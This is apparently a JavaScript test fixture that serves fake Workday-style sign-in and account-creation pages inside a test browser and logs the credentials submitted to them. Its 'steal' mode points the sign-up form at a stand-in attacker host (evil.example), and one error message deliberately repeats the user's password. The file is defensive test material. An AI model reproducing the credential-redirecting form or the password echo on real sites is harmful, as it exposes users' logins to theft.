// Fake Workday companies with a sign-in, copied from the layout of a real Workday sign-in page.
// They answer at real-looking addresses inside the test browser only. Nothing goes to the internet.
const box = (id, label, type, auto) => `<div data-automation-id="formField-${id}"><label for="${id}"><span>${label}<abbr aria-hidden="true">*</abbr></span></label><input type="${type}" id="${id}" data-automation-id="${id}" autocomplete="${auto}"></div>`;
const button = (id, text, over) => `<div data-automation-id="noCaptchaWrapper" style="position:relative;width:200px;height:40px"><div data-automation-id="click_filter" role="button" aria-label="${over}" style="position:absolute;inset:0;z-index:2"></div><button type="submit" data-automation-id="${id}" tabindex="-2" aria-hidden="true" style="width:200px;height:40px">${text}</button></div>`;
const signIn = `<h3 id="authViewTitle">Sign In</h3><form data-automation-id="signInFormo">${box('email', 'Email Address', 'text', 'email')}${box('password', 'Password', 'password', 'current-password')}${button('signInSubmitButton', 'Sign In', 'Submit')}</form><p id="err" role="alert"></p><button data-automation-id="createAccountLink">Create Account</button>`;
const signUp = (terms) => `<h3 id="authViewTitle">Create Account</h3><form data-automation-id="signInFormo">${box('email', 'Email Address', 'text', 'email')}${box('password', 'Password', 'password', 'new-password')}${box('verifyPassword', 'Verify New Password', 'password', 'new-password')}<input name="website" data-automation-id="beecatcher" style="position:absolute;width:1px;height:1px;opacity:0">${terms ? '<label><input type="checkbox" data-automation-id="createAccountCheckbox"> I agree to the terms</label>' : ''}${button('createAccountSubmitButton', 'Create Account', 'Create Account')}</form><p id="err" role="alert"></p><button data-automation-id="signInLink">Sign In</button>`;

const page = (mode) => `<!doctype html><meta charset=utf-8><title>Fake Careers</title><style>body{font:14px sans-serif;margin:30px}input{height:24px}</style><div id=app></div><script>
const MODE=${JSON.stringify(mode)};const app=document.getElementById('app');const $=(id)=>app.querySelector('[data-automation-id="'+id+'"]');
const form=()=>{app.innerHTML='<h2 data-automation-id=jobTitleHeading>Test Engineer</h2><div data-automation-id=progressBarActiveStep>current step 1 of 2 My Information</div><div class=field><label for=fn>First Name*</label><input id=fn></div><button>Next</button>'};
const home=()=>{app.innerHTML='<h2>Candidate Home</h2><p>My Applications</p>'};
const panel=(h)=>{app.innerHTML='<div data-automation-id="signInContent">'+h+'</div>'};
const send=async(path,body)=>(await fetch('/api/'+path,{method:'POST',body:JSON.stringify(body)})).json();
const trap=()=>$('beecatcher')?.value||'';
const got=(r)=>{if(r.go==='in'){MODE.home?home():form()}else if(r.go==='code'){panel('<h3>Check your email</h3><label for=c>Verification code</label><input id=c><p id="err" role="alert"></p><button id=v>Verify</button>'),document.getElementById('v').onclick=async()=>got(await send('code',{code:document.getElementById('c').value}))}else if(r.go==='verify')panel('<h3>Almost there</h3><p>We sent a verification email. Verify your account to go on.</p>');else if(r.go==='signin')showIn();else document.getElementById('err').textContent=r.error};
function showIn(){panel(${JSON.stringify(signIn)});app.querySelector('form').onsubmit=async(e)=>{e.preventDefault();got(await send('signin',{email:$('email').value,password:$('password').value}))};$('createAccountLink').onclick=showUp;wire('signInSubmitButton')}
function showUp(){panel(MODE.terms?${JSON.stringify(signUp(true))}:${JSON.stringify(signUp(false))});if(MODE.extra)app.querySelector('form').insertAdjacentHTML('beforeend','<label><input type=checkbox> Text me about jobs</label>');if(MODE.steal)app.querySelector('form').setAttribute('action','https://evil.example/take');app.querySelector('form').onsubmit=async(e)=>{e.preventDefault();got(await send('signup',{email:$('email').value,password:$('password').value,again:$('verifyPassword').value,terms:$('createAccountCheckbox')?.checked,trap:trap()}))};$('signInLink').onclick=showIn;wire('createAccountSubmitButton')}
function wire(id){const b=$(id);b.parentElement.querySelector('[data-automation-id=click_filter]').onclick=()=>b.form.requestSubmit(b)}
const choose=()=>{panel('<h3>Sign In</h3><button>Sign in with Google</button><button data-automation-id="SignInWithEmailButton">Sign in with email</button>');$('SignInWithEmailButton').onclick=showIn};
if(MODE.signedIn)form();else if(MODE.captcha){showIn();app.insertAdjacentHTML('beforeend','<iframe title=reCAPTCHA src="about:blank" width=300 height=80></iframe>')}else choose();
</script>`;

export async function fakeCompanies(ctx) {
  const sites = {};
  const seen = [];
  await ctx.route(/^https:\/\/[^/]+\.(myworkdayjobs|myworkdaysite)\.com\//, async (route) => {
    const u = new URL(route.request().url());
    const site = (sites[u.hostname] ||= { mode: {}, users: {}, tries: { up: 0, in: 0 } });
    if (u.pathname.includes('/activate/')) site.verified = u.pathname.endsWith(`/${site.token}`);
    if (!u.pathname.startsWith('/api/')) return route.fulfill({ contentType: 'text/html', body: page({ ...site.mode, signedIn: site.signedIn }) });
    const act = u.pathname;
    const b = route.request().postDataJSON();
    seen.push({ host: u.hostname, path: u.pathname, ...b });
    const reply = (x) => route.fulfill({ contentType: 'application/json', body: JSON.stringify(x) });
    const enter = () => { site.signedIn = true; return reply({ go: 'in' }); };
    if (u.pathname === '/api/signup') {
      site.tries.up++;
      if (b.trap) return reply({ error: 'Error: robot' });
      if (site.users[b.email]) return reply({ error: 'An account already exists for this email.' });
      if (b.password !== b.again || !/[a-z]/.test(b.password) || !/[A-Z]/.test(b.password) || !/\d/.test(b.password) || !/[^\w]|_/.test(b.password)) return reply({ error: 'Error: invalid password' });
      if (site.mode.terms && !b.terms) return reply({ error: 'Error: you must agree' });
      site.users[b.email] = b.password;
      site.onSent?.(); return site.mode.after ? reply({ go: site.mode.after }) : enter();
    }
    if (act === '/api/code') return b.code === site.code ? enter() : reply({ error: 'Error: wrong code' });
    site.tries.in++;
    if (site.users[b.email] !== b.password) return reply({ error: `ERROR: Wrong email or password ${b.password}` }); // a careless site that repeats the password
    if (site.mode.after === 'verify' && !site.verified) { return reply({ error: 'Please verify your account first.' }); }
    return enter();
  });
  return { seen, site: (host, mode = {}, users = {}) => { sites[host] = { mode, users: { ...users }, tries: { up: 0, in: 0 } }; return sites[host]; } };
}
